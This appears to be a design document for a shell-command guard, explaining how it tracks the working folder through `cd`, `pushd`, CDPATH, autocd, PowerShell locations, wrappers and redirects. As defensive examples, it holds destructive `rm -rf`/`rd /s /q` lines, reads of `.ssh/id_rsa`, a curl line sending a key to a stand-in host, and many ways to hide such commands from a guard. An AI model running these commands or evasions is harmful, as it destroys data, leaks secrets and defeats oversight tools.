# Where a line is

Part of [the shell guard's design](../shell.md).

A `cd` (or `pushd`, or `Set-Location`) moves the rest of the line. A later
relative path is judged from where it moved to. A `cd` inside a subshell or a
nested script in a process of its own does not reach the rest of the line;
`eval` runs in this shell, so its `cd` does, and so does the `cd` in a string
PowerShell's `Invoke-Expression` runs (`iex 'cd C:\Windows'`), since the session
has one location; in a pipeline only zsh runs the
last stage in this shell, but, as for a `cd`, any stage counts. So do the variables
a program reads (`TF_CLI_ARGS`, `npm_config_call`, `ZIPOPT` and the rest): what an
`eval` or an `iex` sets stays set for the commands after it, past the
assignments and wrappers in front of the `eval` itself, and cmd's `call set X=y`
sets `X` as `set` does (through each `call` in front of it, with its carets taken off); a script in a process of its own sets none. Where a `cd` went is
unknown when its target is, and then so is every relative path after it.
A script a program runs in a folder of its own choosing, which the line does
not say (`git submodule foreach` runs its command in each submodule), is read
as after a `cd` to an unknown place, and the rest of the line is read from
where it was.

A `cd` that may not run, or may fail, leaves the line in more than one folder,
and a later relative path, a redirect and a reach are judged from each of them,
so the line is as risky as the worst of them. A `cd` may not run behind `&&`
or `||`, in a branch of an `if` or a `case`, in a loop or a function body,
behind a wrapper, or in a pipeline stage (a POSIX shell or cmd runs a stage
in a process of its own, so the line stays where it was): `cd /etc; true ||
cd /home/me/work/repo; rm -rf passwd`, `cd /etc; [ -d x ] && cd
/home/me/work/repo; rm -rf ssh`, `false && cd sub; rm -rf ../x` and `cd sub |
true; rm -rf ../x` are each a `delete` beyond the workspace. A plain `cd` (or
`pushd`, `Set-Location`, cmd's `cd`) to a folder that is not there prints an
error and the shell runs the next command where the line was, so it may leave
the line there too, unless it only steps up (`cd ..`, which goes back through
a folder the shell came through): `cd /etc && cd /home/me/work/repo/nonexist;
rm -rf ssh` and `cd sub; rm -rf ../x` are a `delete`, and so is cmd's `cd
C:\Windows & ver || cd C:\Users\me\dev\repo & rd /s /q System32`. A
command on the right side of `&&` runs only when the `cd` before it ran, so it
is judged from where the `cd` went alone: `cd sub && rm -rf ../x`, `cd sub &&
rm -rf build`, `cd src && make` and `mkdir -p out && cd out && rm -rf tmp`
stay safe, and so does `cd sub; rm -rf build` and cmd's `cd sub & del *.obj`,
which are inside the workspace from either folder. That is the `&&` right
after the `cd` (or after a group or a list that ends with it): after a
statement between them the right side runs when that statement succeeded,
whatever the `cd` did, so `cd sub; [ -d build ] && rm -rf ../x` (a test,
`[[ ]]`, `(( ))`, an assignment, a PowerShell expression such as `$true`) is
a `delete`; and so it is after a negated `cd`, which succeeds when the `cd`
failed (`cd /etc; ! cd /home/me/work/repo && rm -rf passwd`, PowerShell's
`-not (Set-Location …) &&`). A `cd` into a folder the line makes is judged as
any other, since the `mkdir` may fail too: `mkdir -p out; cd out; rm -rf ../x`
is a `delete`, while `mkdir -p out && cd out && rm -rf tmp` is safe. A finding
judged from one of the other folders, and not from where the walk has the
line, says so in its reason, which ends `if a cd before it failed or did not
run` (`cd frontend && npm run build; cd ..; rm -rf dist` `deletes a path
outside the workspace if a cd before it failed or did not run`): `&&` after the
`cd`, or `|| exit`, is what keeps the line from going on without it. A
secret a pipeline stage reads from one of them is what the stage hands on, so
`cd ~; cd /home/me/work/repo; cat .ssh/id_rsa | curl -d @- https://x` is a
`send_secret` as well as a `read_secret`. A redirect on the last
command of a list of `&&` is placed the same way (`cd sub && cat <
../../.ssh/id_rsa` is safe). So is the rest of a line after a `cd` before an
`||` whose right side ends the shell (`cd sub || exit 1; rm -rf ../x` is safe;
which right sides end it is in "A script a line writes and then runs" below).
Each later `cd` moves every one of those folders on, so `cd src; cd ..; ls`
may list the folder above the workspace. Past eight folders, the line is also
in a folder only known when it runs, and every relative path after it is
unknown (see the limits above: the folders double with each plain `cd`). A
`cd ..` right after `&& cd a` goes back to where the list began, which is
where the line stayed if `cd a` failed, so it adds no folder. A redirect is
judged once for each folder it may be opened from, however many units after a
`cd` the folder stays one of them, so a line that repeats a `cd` takes time
that grows with its length. What a run of a file the
line wrote is judged from is in "A script a line writes and then runs" below.

When the line sets `CDPATH` (an assignment, `export`, one in front of the
`cd`, wherever it is in the line), a POSIX `cd` or `pushd` to a relative name
that does not start with `.` or `..` looks it up in each folder `CDPATH` names
first, so it goes to a place only known when it runs: `CDPATH=/; cd etc; rm
-rf passwd` and `export CDPATH=~; cd .ssh; rm -rf id_rsa` are a `delete` of a
path only known when it runs, while `CDPATH=/; cd ./sub && rm -rf build` stays
safe. However the line sets it counts: `printf -v CDPATH`, `${CDPATH:=…}`,
zsh's `cdpath[1]=`, `mapfile` and `readarray`, `getopts`, and a nameref
(`declare -n r=CDPATH`, or one whose name is only known when it runs, which
may name `CDPATH`). So does bash's `cdable_vars` or zsh's `cdablevars`, which
the line turns on (`shopt -s cdable_vars`, `setopt CDABLE_VARS`, a word that
names it however zsh spells it, or an option only known when it runs): `cd x`
then goes to the folder `$x` holds when there is no folder `x`, so `shopt -s
cdable_vars; x=/etc; cd x && rm -rf passwd` is a `delete` of a path only known
when it runs.

zsh's `autocd` runs a command of one word as a `cd` to it when the word
names a folder and is no command zsh can run, and bash's (`shopt -s
autocd`) does the same in an interactive bash. So after the line may have
turned it on, a POSIX command of one word, written out, with no wrapper in
front of it but zsh's precommand modifiers that still look the word up as a
command (`noglob`, `nocorrect`, `-`, `time`, and `!`), that is not one of
zsh's builtins or reserved words, nor a function or an alias the line
defines, is read as a plain `cd` to the word that may fail, and leaves the
line in both folders (`Unit::autocd`, set in `Split::push`): `setopt autocd;
/etc; rm -rf passwd` is a `delete` of `/etc/passwd`, as `setopt autocd; ..;
rm -rf x`, `setopt autocd; noglob /etc; rm -rf passwd` and `setopt autocd; ~;
rm -rf .ssh` are, and `setopt autocd; ~/.ssh; cat id_rsa` reads a key. The
`cd` looks through `CDPATH` and `cdable_vars` as a written one does, so
`CDPATH=/; setopt autocd; etc; rm -rf passwd` and `setopt autocd cdablevars;
x=/etc; x; rm -rf passwd` are a `delete` of a path only known when it runs. It
counts however the line turns it on, read as `extendedglob` is
(`extended_glob::AUTO_CD`): `setopt autocd`, `AUTO_CD` or `auto_cd`, `unsetopt
noautocd`, the letter `-J` (`set -J`, `setopt -J`, `unsetopt +J`), `set -o
autocd`, `emulate zsh -o autocd`, `options[autocd]=on`, an option only known
when it runs (`setopt $opt`), `source` (whose file the guard does not read),
bash's `shopt -s autocd` and `shopt -s` with a name only known when it runs
(`shopt -s $o`), and an `eval`, a `trap` or an alias that does, which run in
this shell; and a shell started with it runs its script so (`zsh -o autocd
-c`, `zsh -J -c`, `zsh --auto-cd -c`, `bash -O autocd -c`). Turning it off
is not read: once on, it stays on for the rest of the line. zsh reads it
only from the commands it reads on its input, and bash only in an
interactive shell, which may be how the line is given, so the guard does not
ask how: `bash -c 'shopt -s autocd; /etc; rm -rf passwd'` is a `delete` too.
A function body, a loop, an alias's value or a trap's action may run after
the line turns it on, wherever it is written, so when the line turns it on
anywhere, the line is read again with their commands of one word read so, as
for `extendedglob` (see [Extended patterns](splitting.md#extended-patterns)): `f() {
/etc; }; setopt autocd; f; rm -rf passwd`, `for i in 1 2; do /etc; setopt
autocd; done; rm -rf passwd` and `trap '/etc; rm -rf passwd' EXIT; setopt
autocd` are a `delete`. A script
in a process of its own turns it on for itself only (`zsh -c 'setopt
autocd'; /etc; rm -rf passwd` stays safe), and so do `setopt autocd; src;
ls`, `setopt autocd; src && rm -rf build` and `/etc; rm -rf passwd` without
it.
A device (`$null`, `NUL`, `NUL:`, `CON`, `/dev/null`, and the other names
Windows keeps for one: `AUX`, `PRN`, `COM1` to `COM9`, `LPT1` to `LPT9`) is
the same in any folder, so it is read as written, before the path is joined to
where a `cd` moved: `cd $dir; python x.py > $null` and `cd $dir; python x.py >
AUX` write nothing, while `> out.txt` stays an overwrite of a file only known
when it runs (and so does `> COM10` or `> AUX.txt`, which are files).
`\\.\NUL`, in any case, is the null device too; anything else in the `\\.\`
namespace (`\\.\PhysicalDrive0`) stays a disk. `$null` is the device only in
PowerShell, and only as the null value itself. In a POSIX shell it is the variable
`null`, only known when it runs; in cmd, and quoted in PowerShell (`'$null'`), it
is a file name like any other, joined to where the `cd` went.

## Wrappers that start a command in a folder

A wrapper or a runner that starts its command in a folder of its own option
moves that command, and only it: its relative paths, the script it runs and
the code it is given are judged from that folder, as after a `cd` that ran,
and the rest of the line from where it was (`env -C / true; rm -rf etc` is
safe). The options read so are `env -C DIR` (`--chdir`), `sudo -D` and `run0
-D` (`--chdir`), pnpm's `-C` and `--dir`, yarn's and bun's `--cwd`, uv's
`--directory`, PowerShell's `Start-Process -WorkingDirectory` and `pwsh` or
`powershell -WorkingDirectory` for the script given with `-Command`, and cmd's
`start /d DIR` (`/dDIR`), which names the drive too, and `wsl --cd DIR`, a
Linux path (see [Wrappers and scripts](wrappers-and-scripts.md#wrappers-and-scripts)): `env -C ~ rm -rf .ssh`,
`pnpm --dir ~ exec rimraf .ssh` and `start /d C:\Windows cmd /c rd /s /q
System32` are `delete`, `env -C sub make` and `start /d build cmd /c del
x.obj` are safe. When one is given more than once, the last counts. A folder
only known when it runs makes the command's relative paths known only when
they run.

Each is read the way its program reads its options. `env` and `sudo` read
theirs as `getopt_long` does: in a bundle (`env -iC DIR`, `sudo -nD DIR`),
with the value joined (`-CDIR`), and a long option by any prefix that names it
alone (`env --ch DIR`, `sudo --chd DIR`). `env -S STRING` (`--split-string`,
also `-S'…'`) splits the string into words, as `env` does, and reads them again
as its own arguments in its place, so `env -S '-C / rm -rf etc'` is `delete`. A
`${NAME}` in it, outside single quotes, is filled in from `env`'s environment,
so the word it stands in is only known when it runs (`env -S 'rm -rf ${HOME}'`
deletes a path only known when it runs). A string `env` refuses (any other
`$`, an escape it does not know, a quote left open) runs nothing, since GNU's
and BSD's `env` both stop there; it is still read as the shell line it looks
like, so `env -S 'rm -rf $HOME'` stays `delete`. BSD's `env -P altpath` and
FreeBSD's `-L` and `-U user[/class]` take a value, so `env -P /bin -C / rm -rf
etc` is `delete`. `pwsh` takes any prefix of `-WorkingDirectory` from `-wo`
on, and `-wd`, also joined with a colon (`-wo:DIR`), and drops a second
leading dash before it matches a parameter, as pwsh does (`--wd DIR`, `--c`).
npm's and npx's `--prefix` (`-C`) is read as npm reads its options, so
`--prefi` too. A cmd line reads what `bun --cwd DIR` starts as it reads what
`bun` starts without it.

Two of them name a project rather than the folder the command runs in, and
whether the runner also starts the command there has changed between
versions, so the command is judged from both folders: `uv run --project DIR`,
and npm's and npx's `--prefix` for what `npm exec` runs (npm 11 runs it where
the line is). So `npm --prefix a/b/c exec rimraf ../..` is `delete`, as is
`npm --prefix ~ exec rimraf .ssh`.

A project the runner sets up from a file is code it runs: a `Gemfile` is Ruby
bundler evaluates, and uv builds a project with its build backend. So a
project named outside the workspace (`bundle exec --gemfile=/tmp/x/Gemfile`,
`BUNDLE_GEMFILE=/tmp/x/Gemfile bundle exec`, `uv run --project /tmp/p`, `uv
--directory /tmp/p run`) is `unknown`, `runs code from a project file outside
the workspace`, unless the line has a finding of its own; it is judged with
the directories, as an import of inline Python is, so after `cd /tmp` a
relative one is outside too. One inside the workspace is as before. `rake` and
`rails` (`spring rake`, `ruby bin/rake`) load the project of the folder they
run in, its `Rakefile` and `rakelib`, or the application: they set up the
project of `.` as a runner with no option does, so `cd /tmp && rake` and `cd ~
&& rails s` are `unknown` too, after the `cd` of a place only known when it
runs as well, and a Ruby's `-C` moves the folder (`ruby -C /work/app bin/rake`
is the project of `/work/app`). The commands of `rails` that load no
application (`new`, `plugin`, `version`, `help`, `-h`, `--help`, `--version`,
and `rails` alone) set none up. A runner
with no such option sets up the project of where the line is, which is judged
the same: `cd /tmp && bundle exec rake` and `cd /tmp && uv run pytest` are
`unknown`, as is every subcommand of bundle but `version`, `help`, `config` and
`init`, and none (`install`), with or without a `--gemfile` (`uv tool run`
sets up none). A known limit: bundler and uv look for the project's file in
the folders above the one they run in too, which the guard does not follow,
so a project file in a folder above the workspace's, found from a folder of
the workspace, is not seen.
A redirect on a `cd` (`chdir`, `pushd`, `Set-Location`) is opened before the
command runs, so its file is placed from the folder the command starts in, not
the one it goes to: `cd sub < ../../.ssh/id_rsa` opens the same key `cat
../../.ssh/id_rsa` does (`read_secret`), `cd ../.. < .ssh/id_rsa` reads
`<cwd>/.ssh/id_rsa`, and `cd sub > ../x` writes `<cwd>/../x`. The same holds in
cmd (`cd sub > ..\x.txt`) and for `effect_paths`: `cd x < f` lists `<cwd>/f`.
The redirect of the next command is placed from where the line now is. What
the shell expands for the `cd` itself is expanded before it runs too, so what
a substitution in its words, its assignments, its redirects, its
here-document or its here-string runs starts where the `cd` starts, not where
it goes: `cd sub <<< "$(cat ../../.ssh/id_rsa)"`, `cd sub < <(cat
../../.ssh/id_rsa)`, `cd sub <<EOF` with `$(cat ../../.ssh/id_rsa)` in its
body, `cd "$(cat ../../.ssh/id_rsa)"` and `X=$(cat ../../.ssh/id_rsa) cd sub`
read the key (`read_secret`), while `cd sub <<< "$(cat ../../../.ssh/id_rsa)"`
reads `<cwd>/../../../.ssh`, which holds none, and `cd ~ <<< "$(rm -rf .ssh)"`
deletes the workspace's `.ssh`. What runs after the `cd` is placed where it
went (`cd sub $(true) && cat ../../.ssh/id_rsa` is safe), and when the folder
the `cd` starts in is not certain (below), what it expands is read from every
folder that may be it (`for i in 1 2; do cd .. <<< "$(cat ../.ssh/id_rsa)";
done` reads the key on the second pass). In a
POSIX shell only a redirect on the command itself is read this way, and that
includes a `cd` after `&&`, `||`, `|` or `!` (`ls && cd sub < ../../.ssh/id_rsa`,
`cd ~ && cd sub < .ssh/id_rsa`: the grammar puts the redirect on the whole list,
and it is read as the last command's). The file a group, a loop, a branch or a
subshell is redirected from is opened before its body runs, so it is placed from
the folder the line is in when that statement begins, not from the one a `cd` in
the body leaves it in. When the statement is the last command of a list (`cd ~
&& { cat; } < .ssh/id_rsa`, `cd ~ && while read l; do …; done < f`), the grammar
puts the redirect on the whole list, but the shell opens it after the commands
before it ran, so "when the statement begins" is after them: the folder and the
count of `cd`s are taken just before that last command, not before the list,
and the redirect is on that last command only (the key above is read from
`~`, and a `send_secret` pipe after it finds it). A `cd` before it that may not
have run (after `||`, or the right side of `&&` or `||`) makes the folder
uncertain, as for a `cd` above, while a plain `cd` that may have failed does
not when the last command is after the `&&` that follows it: that command
then does not run. A pipeline's last stage starts where the
pipeline starts (`cd ~ | { cat; } < .ssh/id_rsa` opens it from the folder the
line is in). `{ cd sub; cat; } < ../../.ssh/id_rsa` and `while read
l; do cd sub; done < ../../.ssh/id_rsa` open the same key `cat
../../.ssh/id_rsa` does (`read_secret`), `{ cd sub; ls; } > ../x` writes
`<cwd>/../x`, while `{ cd ../..; cat; } < .ssh/id_rsa` reads `<cwd>/.ssh/id_rsa`
and `{ cd ../..; ls; } > x` writes `<cwd>/x`. What a here-string or a
here-document on such a statement runs is expanded before the body too, so
it is read from the folders the redirect would open its file from, not from
where the body left the line: `if true; then cd sub || exit; fi <<< "$(rm -rf
../x)"` and the same with a here-document delete `<cwd>/../x`, and `while
read l; do cd ../..; done <<< "$(cat .ssh/id_rsa)"` reads the workspace's
`.ssh`, which holds no key of the user's. The grammar reads no here-string on
a group (`{ cd sub; } <<< x`), and such a line is `unreadable`. When that folder is not certain,
the redirect is placed from every folder that may be it, as for a `cd` above:
where the line is when the statement ends too if the statement is in a loop or
a function body, and where the line began too if an earlier `cd` may not have
moved it. A `cd` in the body that may not have run (in a branch of an `if` or a
`case`, after `&&` or `||` or on the left of `||`, in a loop body, in a pipeline
stage or behind a wrapper) leaves the line in a folder that is not certain. The
redirect itself still opens from where the statement began, but the line may
end there or where the `cd` took it, so a later run of a file it wrote is
judged from both folders, as after any `cd` that may not have run (see "A
script a line writes and then runs" below). `if
false; then cd sub; else echo x; fi > x.sh; bash x.sh`, `{ echo x; false && cd
sub; } > x.sh; bash x.sh` and `for i in $l; do cd sub; echo x; done > x.sh; bash
x.sh` may run the `x.sh` they wrote, when the `cd` did not run, so they are
`unknown`, as the same `cd` at the top level is; so are `{ cd sub; echo x; } >
x.sh; bash x.sh` and `if true; then cd sub; fi > x.sh; bash x.sh`, whose plain
`cd` may have failed and left the line where it wrote `x.sh`, while `{ cd sub;
echo x; } > x.sh && cd sub && bash x.sh` runs `sub/x.sh` and stays safe. An
`if` whose condition is `true` or `:` alone, with no `elif` or `else`, runs
its body, so a `cd` in it is not one that may not have run (unless a function of that name is defined, or the
line has an `alias`, `enable` or `disable`, which can change what the name
stands for). That is all it changes: for the option, a function definition and
where a later `cd` starts it is a branch like any other `if`. After such a
statement a later `cd` moves the line on from both folders: `{ echo x; false &&
cd sub; } > x.sh; cd ..; bash x.sh` may run the `x.sh` it wrote, and so may
`{ false && cd s; } > x0.sh; false && cd t; bash x0.sh`, where each `cd` may
not have run.

## A function whose body moves the line

A redirect on a call to a function whose body moves the line
(`f() { cd sub; }; f < ../../.ssh/id_rsa`) is opened before the body runs as
well, from the folder the line is in when the function is called. The walk
applies the body's `cd` once, where the function is defined, so it cannot name
that folder after the definition unless nothing has moved the line since: it
places the redirect from the folder the function was defined in and from where
the line is when the redirect is read when no `cd` was read between the
definition and the call, the function was not called before, and the line was
surely where the definition was read. Otherwise (`f() { cd sub; cat; }; cd x; f
< ../../../.ssh/id_rsa`, `f; f < …`, `ls || cd a; f() { …; }; f < …`, a call in
a loop, a call to a function that calls one that moves the line) the folder is
only known when it runs, and the line is `unknown` for a name relative to the
folder; a redirect that names none (`2>&1`, `>&2`, `> /dev/null`, `~/x`) is
placed from where the line is. A `cd` that never reaches the line does not
count as the body moving it: one in a subshell `( … )` or a `$( … )` does not
move the statement (`for d in */; do (cd "$d" && make); done > ../log` opens
`../log` from where the line is). A `cd` behind `command`, `builtin` or `time`,
in any stage of a pipeline (zsh runs the last in this shell), in the background
or behind `env` or `nohup` may or may not reach the line, so the walk counts it
as moving it, and a function with one is a function that moves the line: `f() {
command cd sub; cat; }; f < ../../.ssh/id_rsa`, `f() { cd sub & cat; }; f <
../../.ssh/id_rsa` and `f() { cd sub | cat; }; f; f > log` are read like the
same with a plain `cd`. A redirect placed from the folders of more than a few
dozen functions that move the line, each defined in another folder, is
`unknown`, not judged from each of them. A later definition of a function
that the line surely runs in its own shell replaces the earlier one of the same
name, so a name defined many times is read once, and `unknown` once however
many calls reach it. One that may not run there is kept beside the earlier one,
since the earlier one may be the function a call reaches: the right side of
`&&` or `||`, a branch of `if` or `case`, a loop, a function body, the
background, a subshell `( … )`, a `$( … )` or `<( … )`, a pipeline stage and a
script in a process of its own (`bash -c`). So `f() { :; } > .bashrc; cd ~;
false && f() { cd .; }; f`, `… ; (f() { cd .; }); f` and `… ; f() { cd .; } & f`
are `unknown` and `f() { echo x; } > .bashrc; cd ~; f() { cd .; }; f` is not. A
line that defines more than a few hundred functions that move the line or whose
definition is redirected (a name defined again counts again, kept or replaced)
is `unknown`, and says so once, instead of placed from where each function was
defined. A redirect written on the
definition itself (`f() { cd sub; cat; } < ../../.ssh/id_rsa`) is opened at each
call, before the body, so it is placed like a group's, from the folder the line
is in where the function is defined, not from where the body ends; a name
relative to the folder (not `/dev/null`, `~/x` or `2>&1`) that a call reaches
after a `cd`, a second call of a function that moves the line, a call in a loop
that later moves the line, or from a definition the line may not have reached,
is `unknown` too. In PowerShell a `$()` in a command's arguments runs in the
session before the command, so what it runs is read from where the command
starts (`Set-Location $(Get-Content ..\..\.ssh\id_rsa)` reads the key), and a
redirect inside it from where the line is there. Once such an argument has
moved the session itself (`cd $(cd ..\..; 'x' > y.txt; 'sub')`), the arguments
that follow run where it left the session, before the command too (`cd ~
$(cd sub) $(Remove-Item -Recurse .ssh)` removes the `.ssh` in `sub`); a redirect
that follows that argument is read from both folders (`Set-Location $(cd
..\..; 'sub') > x.txt` writes two folders up, or where `sub` is from there, as
the session ran the argument before it opened the file). Once all are read, the
command moves the session on from where the argument left it, and may fail and
leave it there, so what follows the command is read from both folders.

The folder a `cd` starts in is not always certain, and the redirect is then
placed from both places, the one the `cd` starts in and the one it goes to, so
either can make the line risky. It is not certain when the `cd` is in a loop
or a function body, which runs again from where the last pass left the line
(`for i in 1 2; do cd .. > x; done` writes `<cwd>/../x` on the second pass;
`f() { cd .. > x; }; f; f`; in PowerShell `foreach`, `ForEach-Object`, `while`,
`for` and `function`; the guard does not count a loop's passes, so a loop
whose `cd` goes on from where it is also opens it from a folder only known
when it runs, as in "Function bodies and loops" above: `for i in 1 2; do cd
sub > out.txt; done` is an `overwrite` of a file only known when it runs),
and when an earlier `cd` may not have moved the line: it
ran in a pipeline stage or in the background, on the right of `&&` or `||`, in
a branch of an `if`, `case` or `switch` or a `try`, on the left of `||` (not
one whose right side ends the shell, `cd s || exit`: see "A script a line
writes and then runs" below), or through a wrapper that runs it as a program
or in a shell of its own, such as
`env`, `nohup`, `timeout`, `coproc` or cmd's `start` (`cd sub || cd .. > ../x`,
`if false; then cd sub; fi; cd .. > ../x`, `env cd sub; cd .. > ../x`; the same
in PowerShell and cmd). Only a `cd` after one of those is read this way: a
redirect on a `cd` that follows a plain `cd` and `;` is placed from where the
line is, as before.

## Locations in PowerShell, and pushd

In PowerShell, `cd -` and `cd +` go back or forward in location history, so the
place is only known when it runs.

A PowerShell session has one location, whatever scope a block runs in, and
some of what moves it is not a `cd` the line shows. Then the place, and every
relative or rooted path after it, is only known when it runs: a script block or
a script run by a name only known when it runs (`& $b`, `. $b`, `&
(Get-Command f)`; a block written out, `& { … }`, is read where it stands), an
`Invoke-Expression` of a string not written out (`iex $s`, `iex "cd $d"`, a
download), and the process's own folder set by
`[Environment]::CurrentDirectory = …` or `[IO.Directory]::SetCurrentDirectory`,
which a .NET call and a program the session starts may take. A method of
`$ExecutionContext.SessionState.Path` is the cmdlet it stands for, read with
the string it is given: `SetLocation('C:\Windows')` is `Set-Location
C:\Windows`, `PushCurrentLocation`, `PopLocation` and `SetDefaultLocationStack`
the stack steps below. Called on anything else (a variable that may hold the
paths) the place, and the stack, are only known when it runs.

`Set-Location`, `Push-Location` and `Pop-Location` are read by their own
parameters, so the value of `-StackName` is not the folder: `Push-Location
-StackName s C:\Windows` goes to `C:\Windows`. `Push-Location` with no path
saves where the line is and stays there, and `Set-Location -StackName s` only
picks the stack the others use when not given one. The line keeps the folders
`Push-Location` saved, on each stack by name, so a `Pop-Location` goes back to
the last one saved on its stack, and to every other folder the line may have
been in then: `Push-Location src; Pop-Location; Remove-Item -Recurse build`
deletes `<cwd>\build`. Only a step the line is certain to take, in order, is
kept. After one that may not run or may run again (in a branch, a loop, a
function body, on the right of `&&` or `||`, behind a wrapper, or in an action
that runs later), after a block or a script the guard does not read that may
move the line (`& $b`, `iex $s`), which may save or take a folder too, and
after a `Pop-Location` of a stack the line did not fill,
which holds what the session saved before the line, or of a stack only known
when it runs, a `Pop-Location` goes to a place only known when it runs.
The same holds after a location cmdlet in a later stage of a pipeline, which
runs once for each item and may take its folder and its stack from each
(`Import-Csv s.csv | Pop-Location`); after one given an argument that does not
bind (`Pop-Location -WhatIf`, `Pop-Location x`, `Push-Location -Foo x`, an
unknown or ambiguous parameter, a value parameter with no value, more folders
than it takes, or a splat), which stops it before it does anything; and once
the line defines a function or sets an alias named as one of them
(`function Pop-Location { }`, `Set-Alias popd Get-Date`), or an alias whose
name is only known when it runs (`Set-Alias $n …`, `Import-Alias`), which may
stand in for it. A process or a runspace of its own (a job's block, a thread
job's, a `ForEach-Object -Parallel` block, a nested `pwsh -Command`) starts
with empty stacks, so a `Pop-Location` there takes nothing the line saved and
goes to a place only known when it runs (`Push-Location C:\Windows; Start-Job
{ Pop-Location; Remove-Item -Recurse System32 }` deletes
`C:\Windows\System32`), and the line's stacks are as they were after it.

The blocks of `Start-Job` run in a process of their own, so a `cd` in them does
not move the line. They start in its `-WorkingDirectory`, joined to where the
line is (`Start-Job -WorkingDirectory ~ { Remove-Item -Recurse .\build }` deletes
`~\build`), and where the line is when it names none, as PowerShell 7 starts
them; Windows PowerShell 5.1 starts such a job in `~\Documents`, which the guard
does not read. They are read after the
rest of the command, whose arguments and redirects the session runs before the
job starts. When a job has more than one block and one of them moves, which
runs first (`-InitializationScript` runs before the block, wherever it is
written) is not read, and every path in them is only known when it runs.

In a POSIX shell `pushd` has options before its folder, as `cd` has, and none
of them is the folder: `-L` and `-P` are skipped (`pushd -P ~/.ssh && cat
id_rsa` reads `~/.ssh/id_rsa`, a secret, like `cd -P ~/.ssh`), and `-n` changes
the stack of folders without moving, so `pushd -n ~/.ssh && cat id_rsa` reads
`<cwd>/id_rsa` and lists no option as a path. `--` ends the options. Where a
`pushd` goes is only known when it runs when it has no folder (`pushd` alone
swaps the top of the stack), a stack index (`+1`, `-1`), `-` (the folder
before), a word only known when the line runs before the folder, or an option
the guard does not know (`-q`, `--help`): every relative path after it is
unknown too.

## Devices, drives and variables that name a place

In PowerShell a bare `NUL` or `CON` is the device only on the file system
(`Temp:` is a drive of the file system).
After a `cd` to the registry, `Env:`, `Variable:`, `Function:` or `Cert:`, to
a drive the line makes with `New-PSDrive`, or to
a place only known when it runs (it may be a registry key), it is an ordinary
item name there, so deleting, moving or changing it (`Remove-Item NUL`,
`Move-Item NUL x`, `Set-ItemProperty NUL`, `New-Item NUL`) changes the item of
that name, and a bare name is joined to where the `cd` went like any other.
Writes by a file system path (`> NUL`, `Out-File NUL`, `Tee-Object NUL`,
`Invoke-WebRequest -OutFile NUL`) fail in such a provider and stay harmless.
`Set-Content`, `Add-Content` and `Clear-Content` do not: the `Env:`,
`Variable:`, `Function:` and `Alias:` providers take content, so
`cd Function:; Set-Content NUL ...; NUL` defines and runs a function named `NUL`,
and they are judged as an item of the folder like a delete. So is the
destination of `Copy-Item` and `Move-Item`, which in the registry is a key.
A `$null` destination of those is no destination, so the item goes to the
folder the line is in. So does a `$null` or missing path of `New-Item` (with
`-Name` the path is optional). With `-Name` the item is `Path\Name`, judged as
that one path, so a `..` in the name is applied and a device path (`NUL`, `CON`)
is never the item itself. `$null` is the null value in any provider.

In PowerShell a rooted path with no drive (`\x`, `/x`, as in `cd \`) is on the
drive or share of the folder before it, so after `cd HKCU:\Software\Foo` it is
`HKCU:\x`, after `cd Function:` it is `Function:\x`, and after `cd
\\server\share\x` it is `\\server\share\x` (`\\?\UNC\server\share\x` and
`\\?\C:\x` are read for the share and the drive they name; another `\\?\` or
`\\.\` folder has no root the guard reads, so the path is only known when it
runs); it is on the file system only when the folder before it is (a disk, a
share, or no earlier `cd` at all).
When that folder is only known when it runs, or is a provider path with no drive (`Registry::HKEY_CURRENT_USER\...`),
so is the rooted path. `~` is the home of the provider the folder is in, and
only the file system has one: after a `cd` to the registry, `Function:`, a
provider path, or a place only known when it runs, `cd ~` fails and the line
stays where it was, so a path starting with `~` is only known when it runs, and
so is a `cd` with no path. A `Set-Location` or `Push-Location` that is not the
first stage of its pipeline gets its path from the pipeline, not from home. A
drive's name may hold any character but `/ \ . ~`, a separator and a wildcard (`my_reg:`), so any such
name before a colon, other than one letter, is a drive that is not a disk. Once
the line makes a drive (`New-PSDrive`, `ndr`, `mount`), anywhere in its text,
even after the `cd` (a function body, a loop), a single letter in a `cd`
(`cd X:`) may be that drive and not a disk, so the place is only known when it
runs. Without one, a letter is a disk.
After a `cd` to a known place on the file system, the device is read as
written for every command. cmd and POSIX have no other provider.

A variable that names a place (`$HOME`, `%TEMP%`, `$env:TEMP`) stops naming it
once the line sets it anywhere: `TMPDIR=$HOME`, `set TEMP=...`, `unset HOME`.

